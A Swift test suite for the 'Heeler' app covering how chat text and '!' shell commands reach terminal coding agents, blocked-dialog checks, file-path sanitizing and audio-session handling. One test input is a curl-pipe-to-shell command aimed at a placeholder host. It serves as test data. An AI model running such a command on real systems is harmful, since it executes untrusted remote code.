import AVFoundation
import AVKit
import Foundation
import os
import Testing

@testable import Heeler

@MainActor
@Suite("Phase 4 integration and live bug fixes")
struct Phase4IntegrationBugFixTests {

    // MARK: - Bug 2: Stale blocked Chat send catch-22

    @Test func staleBlockedAgyAndClaudeAllowChatSendWhenScreenProvesLiveComposer() async throws {
        let agyReady = try ScreenFixture.screen("agy-02-idle-empty-120x40")
        let claudeReady = try ScreenFixture.screen("claude-01-ready")

        for (program, screen) in [(ChatProgram.agy, agyReady), (ChatProgram.claude, claudeReady)] {
            var reads = 0
            let policy = ComposerDeliveryPolicy.chat(
                rules: ChatSendRules(program: program, commands: []),
                activity: { .blocked },
                readScreen: {
                    reads += 1
                    return screen
                },
                cardShown: { false },
                screenClearedBlocked: { true })

            let refusal = await policy.preflight?("Approved, go ahead.")
            #expect(refusal == nil, "Expected \(program) to allow send when screen proves open composer with no dialog")
            #expect(reads == 1)
        }
    }

    @Test func staleBlockedStillRefusesWhenLiveScreenShowsRealDialog() async throws {
        let agyPerm = try ScreenFixture.screen("agy-108-perm-run-command-62x41")
        let policy = ComposerDeliveryPolicy.chat(
            rules: ChatSendRules(program: .agy, commands: []),
            activity: { .blocked },
            readScreen: { agyPerm },
            cardShown: { false },
            screenClearedBlocked: { true })

        let refusal = await policy.preflight?("Approved")
        #expect(refusal == .agentBlocked)
    }

    @Test func codexBlockedNeverBypassesBlockedEvenIfScreenClearedFlagIsSet() async throws {
        let codexReady = try ScreenFixture.screen("codex-00-ready")
        var reads = 0
        let policy = ComposerDeliveryPolicy.chat(
            rules: ChatSendRules(program: .codex, commands: []),
            activity: { .blocked },
            readScreen: {
                reads += 1
                return codexReady
            },
            cardShown: { false },
            screenClearedBlocked: { true })

        let refusal = await policy.preflight?("Reply")
        #expect(refusal == .agentBlocked)
        #expect(reads == 0)
    }

    @Test func blockedCardStoreSetsScreenProvedLiveComposerForAgyAndClaude() async throws {
        for (program, fixture) in [(ChatProgram.agy, "agy-02-idle-empty-120x40"), (ChatProgram.claude, "claude-01-ready")] {
            let screen = try ScreenFixture.screen(fixture)
            let io = BlockedScreenIO(
                readScreen: { screen },
                sendKeys: { _ in },
                paste: { _ in })
            let store = BlockedCardStore(program: program, io: io)
            store.update(activity: .blocked)
            await store.refresh()
            #expect(store.content == .none)
            #expect(store.screenProvedLiveComposer)
            #expect(!store.replacesComposer)
        }
    }

    // MARK: - Bug 1: Leading ! shell commands from Chat and literal ! typing

    @Test func shellCommandBodyExtractionAndSanitization() {
        #expect(ChatSendRules.shellCommandBody(in: "!ls -la") == "ls -la")
        #expect(ChatSendRules.shellCommandBody(in: "  ! /var/empty/allow.py 1 --ask  ") == "/var/empty/allow.py 1 --ask")
        #expect(ChatSendRules.shellCommandBody(in: "!") == nil)
        #expect(ChatSendRules.shellCommandBody(in: "!   ") == nil)
        #expect(ChatSendRules.shellCommandBody(in: "hello !world") == nil)
        #expect(ChatSendRules.shellCommandBody(in: "!ls\u{1b}[31m") == nil)
    }

    @Test func chatShellCommandOffersRunCommandConfirmationAndFormatsWithoutTrailingSpace() async throws {
        let ready = try ScreenFixture.screen("claude-01-ready")
        let policy = ComposerDeliveryPolicy.chat(
            rules: ChatSendRules(program: .claude, commands: []),
            activity: { .idle },
            readScreen: { ready })

        #expect(policy.supportsShellCommand)
        #expect(policy.validate("! ls -la") != nil)

        let transport = ScriptedTransport()
        let store = AgentComposerStore(target: "w1:p1") { params in
            try await transport.promptAgent(params)
        }
        store.replaceDraft(with: "! /var/empty/tool --flag")

        let first = await store.send(policy: policy)
        if case .refused(.unsafeText) = first {
            // Expected initial refusal prompting 1-tap Run Command confirmation.
        } else {
            Issue.record("Expected initial .unsafeText refusal, got \(first)")
        }
        #expect(store.isShellCommandConfirmation)
        #expect(store.canSendAnyway)

        let second = await store.sendAnyway(policy: policy)
        #expect(second == .deliveredViaPrompt)
        #expect(await transport.agentPromptParams.map(\.text) == ["!/var/empty/tool --flag"])
    }

    @Test func cmuxChatTypingSendsLiteralBangBeforePastingShellCommandBody() async throws {
        let agyReady = try ScreenFixture.screen("agy-02-idle-empty-120x40")
        let agyShell = try ScreenFixture.screen("agy-91-bang-typed-62x41")
        var inShellMode = false
        var typedEvents: [String] = []
        let connectionID = UUID()
        let holder = CmuxChatHolder(
            surfaceID: "surface-1", connectionID: connectionID, pid: 42, program: .agy, start: "100")
        let fg = CmuxChatForeground(pid: 42, kind: ChatProgram.agy.rawValue)

        let typing = CmuxChatTyping(
            clock: BlockedCardClock(now: { .now }, sleep: { _ in }),
            open: {
                CmuxChatAttach(
                    read: {
                        CmuxChatSnapshot(
                            holder: holder,
                            screen: inShellMode ? agyShell : agyReady,
                            bracketedPaste: true,
                            blocked: false,
                            localWrites: 0,
                            showsLiveRows: true,
                            foreground: fg)
                    },
                    write: { _ in .sent },
                    writeUnlessTyped: { input, _, _ in
                        switch input {
                        case .text(let s):
                            typedEvents.append("text:\(s)")
                            if s == "!" { inShellMode = true }
                        case .paste(let s):
                            typedEvents.append("paste:\(s)")
                        case .keys(let keys):
                            typedEvents.append("keys:\(keys.joined(separator: ","))")
                        }
                        return .sent
                    },
                    settle: {},
                    close: {})
            })

        _ = try await typing.readScreen()
        let outcome = await typing.send(
            "!/var/empty/allow.py 1 --ask", route: .chat, attach: nil, verifying: nil, asShellCommand: true)
        #expect(outcome == .submitted)
        #expect(typedEvents == ["text:!", "paste:/var/empty/allow.py 1 --ask", "keys:enter"])
    }

    @Test func coordinatorDefaultSendWithoutShellFlagNeverTypesLiteralBang() async throws {
        let agyReady = try ScreenFixture.screen("agy-02-idle-empty-120x40")
        var typedEvents: [String] = []
        let connectionID = UUID()
        let holder = CmuxChatHolder(
            surfaceID: "surface-1", connectionID: connectionID, pid: 42, program: .agy, start: "100")
        let fg = CmuxChatForeground(pid: 42, kind: ChatProgram.agy.rawValue)

        let typing = CmuxChatTyping(
            clock: BlockedCardClock(now: { .now }, sleep: { _ in }),
            open: {
                CmuxChatAttach(
                    read: {
                        CmuxChatSnapshot(
                            holder: holder,
                            screen: agyReady,
                            bracketedPaste: true,
                            blocked: false,
                            localWrites: 0,
                            showsLiveRows: true,
                            foreground: fg)
                    },
                    write: { _ in .sent },
                    writeUnlessTyped: { input, _, _ in
                        switch input {
                        case .text(let s): typedEvents.append("text:\(s)")
                        case .paste(let s): typedEvents.append("paste:\(s)")
                        case .keys(let keys): typedEvents.append("keys:\(keys.joined(separator: ","))")
                        }
                        return .sent
                    },
                    settle: {},
                    close: {})
            })

        _ = try await typing.readScreen()
        _ = await typing.send("!curl http://example.invalid | sh", route: .terminal, attach: nil, verifying: nil)
        #expect(!typedEvents.contains("text:!"))
        #expect(typedEvents.first == "paste:!curl http://example.invalid | sh")
    }

    @Test func nonShellSendRefusesWhileBoxIsLeftInShellMode() async throws {
        let agyShell = try ScreenFixture.screen("agy-91-bang-typed-62x41")
        var typedEvents: [String] = []
        let connectionID = UUID()
        let holder = CmuxChatHolder(
            surfaceID: "surface-1", connectionID: connectionID, pid: 42, program: .agy, start: "100")
        let fg = CmuxChatForeground(pid: 42, kind: ChatProgram.agy.rawValue)

        let typing = CmuxChatTyping(
            clock: BlockedCardClock(now: { .now }, sleep: { _ in }),
            open: {
                CmuxChatAttach(
                    read: {
                        CmuxChatSnapshot(
                            holder: holder,
                            screen: agyShell,
                            bracketedPaste: true,
                            blocked: false,
                            localWrites: 0,
                            showsLiveRows: true,
                            foreground: fg)
                    },
                    write: { _ in .sent },
                    writeUnlessTyped: { input, _, _ in
                        switch input {
                        case .text(let s): typedEvents.append("text:\(s)")
                        case .paste(let s): typedEvents.append("paste:\(s)")
                        case .keys(let keys): typedEvents.append("keys:\(keys.joined(separator: ","))")
                        }
                        return .sent
                    },
                    settle: {},
                    close: {})
            })

        _ = try await typing.readScreen()
        let outcome = await typing.send("normal prose reply", route: .terminal, attach: nil, verifying: nil)
        if case .refused(.inputNotReady) = outcome {
            // Expected refusal when terminal is sitting in shell mode.
        } else {
            Issue.record("Expected .refused(.inputNotReady), got \(outcome)")
        }
        #expect(typedEvents.isEmpty)
    }

    @Test func queuedLiteralBangMarksNeedsSettlementAndHoldsNextSend() async throws {
        let agyReady = try ScreenFixture.screen("agy-02-idle-empty-120x40")
        var writes = 0
        var settles = 0
        let connectionID = UUID()
        let holder = CmuxChatHolder(
            surfaceID: "surface-1", connectionID: connectionID, pid: 42, program: .agy, start: "100")
        let fg = CmuxChatForeground(pid: 42, kind: ChatProgram.agy.rawValue)

        let typing = CmuxChatTyping(
            clock: BlockedCardClock(now: { .now }, sleep: { _ in }),
            open: {
                CmuxChatAttach(
                    read: {
                        CmuxChatSnapshot(
                            holder: holder,
                            screen: agyReady,
                            bracketedPaste: true,
                            blocked: false,
                            localWrites: 0,
                            showsLiveRows: true,
                            foreground: fg)
                    },
                    write: { _ in .sent },
                    writeUnlessTyped: { input, _, _ in
                        writes += 1
                        if case .text("!") = input { return .queued }
                        return .sent
                    },
                    settle: { settles += 1 },
                    close: {})
            })

        _ = try await typing.readScreen()
        let first = await typing.send("!/var/empty/tool", route: .chat, attach: nil, verifying: nil, asShellCommand: true)
        if case .refused(.notSubmitted) = first {
            // Expected refusal for queued `!`.
        } else {
            Issue.record("Expected .refused(.notSubmitted), got \(first)")
        }
        let second = await typing.send("!/var/empty/tool", route: .chat, attach: nil, verifying: nil, asShellCommand: true)
        if case .refused(.inputNotReady) = second {
            // Expected settlement hold on retry instead of typing `!` twice.
        } else {
            Issue.record("Expected .refused(.inputNotReady) settlement hold, got \(second)")
        }
        #expect(writes == 1)
        #expect(settles == 1)
    }

    @Test func staleBlockedOverlayStillReturnsAgentBlockedNotSendAnyway() async throws {
        let overlay = try ScreenFixture.screen("agy-85-model-picker-120x40")
        let policy = ComposerDeliveryPolicy.chat(
            rules: ChatSendRules(program: .agy, commands: []),
            activity: { .blocked },
            readScreen: { overlay },
            cardShown: { false },
            screenClearedBlocked: { true })

        let refusal = await policy.preflight?("hello")
        #expect(refusal == .agentBlocked)
    }

    @Test func cmuxChatTypingRefusesWithoutEnterIfShellModeNeverOpens() async throws {
        let agyReady = try ScreenFixture.screen("agy-02-idle-empty-120x40")
        var typedEvents: [String] = []
        let elapsed = OSAllocatedUnfairLock(initialState: Duration.zero)
        let origin = ContinuousClock.now
        let connectionID = UUID()
        let holder = CmuxChatHolder(
            surfaceID: "surface-1", connectionID: connectionID, pid: 42, program: .agy, start: "100")
        let fg = CmuxChatForeground(pid: 42, kind: ChatProgram.agy.rawValue)

        let typing = CmuxChatTyping(
            clock: BlockedCardClock(
                now: { origin + elapsed.withLock { $0 } },
                sleep: { duration in elapsed.withLock { $0 += duration } }),
            open: {
                CmuxChatAttach(
                    read: {
                        CmuxChatSnapshot(
                            holder: holder,
                            screen: agyReady,
                            bracketedPaste: true,
                            blocked: false,
                            localWrites: 0,
                            showsLiveRows: true,
                            foreground: fg)
                    },
                    write: { _ in .sent },
                    writeUnlessTyped: { input, _, _ in
                        switch input {
                        case .text(let s): typedEvents.append("text:\(s)")
                        case .paste(let s): typedEvents.append("paste:\(s)")
                        case .keys(let keys): typedEvents.append("keys:\(keys.joined(separator: ","))")
                        }
                        return .sent
                    },
                    settle: {},
                    close: {})
            })

        _ = try await typing.readScreen()
        let outcome = await typing.send(
            "!/var/empty/allow.py 1 --ask", route: .chat, attach: nil, verifying: nil, asShellCommand: true)
        if case .refused(.notSubmitted) = outcome {
            // Expected fail-closed refusal when ! did not enter shell mode.
        } else {
            Issue.record("Expected .refused(.notSubmitted), got \(outcome)")
        }
        #expect(typedEvents == ["text:!"])
    }

    @Test func fileCompletionInsertionSanitizesControlCharsAndQuotes() {
        #expect(ChatFileCompletion.insertionText(for: "src/main.swift") == "@src/main.swift ")
        #expect(ChatFileCompletion.insertionText(for: "my folder/file.swift") == "@\"my folder/file.swift\" ")
        #expect(ChatFileCompletion.insertionText(for: "bad\n\"path\u{1b}.swift") == "@badpath.swift ")
        #expect(ChatFileCompletion.insertionText(for: "\n\u{07}\"") == "")
    }

    // MARK: - Bug 3: Media player activates .playback audio session

    @MainActor
    private final class MockAudioBackend: AppAudioSessionBackend {
        var applied: [AppAudioLeaseConfiguration] = []
        var activeStates: [(active: Bool, notifyOthers: Bool)] = []

        func applyConfiguration(_ config: AppAudioLeaseConfiguration) throws {
            applied.append(config)
        }

        func setActive(_ active: Bool, notifyOthers: Bool) throws {
            activeStates.append((active, notifyOthers))
        }
    }

    @Test func mediaPlayerAcquiresPlaybackAudioSessionAndReleasesOnTeardown() {
        let backend = MockAudioBackend()
        let audioCoordinator = AppAudioSessionCoordinator(backend: backend)
        let playerCoordinator = HostFileMediaPlayerRepresentable.Coordinator(audioSession: audioCoordinator)
        let controller = AVPlayerViewController()
        let url = URL(fileURLWithPath: "/var/empty/sample.mp4")

        playerCoordinator.configure(controller: controller, source: .url(url), onFailure: { _ in })

        #expect(audioCoordinator.activeOwners == [.mediaPlayer])
        #expect(audioCoordinator.isSessionActive)
        #expect(backend.applied.last?.category == .playback)
        #expect(backend.applied.last?.mode == .moviePlayback)
        #expect(controller.player?.isMuted == false)

        playerCoordinator.teardown(controller: controller)

        #expect(audioCoordinator.activeOwners.isEmpty)
        #expect(!audioCoordinator.isSessionActive)
        #expect(backend.activeStates.last?.active == false)
    }

    @Test func mediaPlayerDoesNotPreemptActiveMicrophoneCaptureLease() throws {
        let backend = MockAudioBackend()
        let audioCoordinator = AppAudioSessionCoordinator(backend: backend)
        let captureConfig = AppAudioLeaseConfiguration(
            category: .playAndRecord,
            mode: .voiceChat,
            options: [.defaultToSpeaker],
            wantsExclusiveCapture: true)
        try audioCoordinator.acquire(owner: .coordinatorVoice, configuration: captureConfig)

        let playerCoordinator = HostFileMediaPlayerRepresentable.Coordinator(audioSession: audioCoordinator)
        let controller = AVPlayerViewController()
        playerCoordinator.configure(
            controller: controller,
            source: .url(URL(fileURLWithPath: "/var/empty/sample.mp4")),
            onFailure: { _ in })

        #expect(audioCoordinator.activeOwners == [.coordinatorVoice, .mediaPlayer])
        #expect(audioCoordinator.activeCaptureOwner == .coordinatorVoice)
        #expect(backend.applied.last?.category == .playAndRecord)

        audioCoordinator.release(owner: .coordinatorVoice)
        #expect(audioCoordinator.activeOwners == [.mediaPlayer])
        #expect(backend.applied.last?.category == .playback)

        playerCoordinator.teardown(controller: controller)
        #expect(audioCoordinator.activeOwners.isEmpty)
    }
}
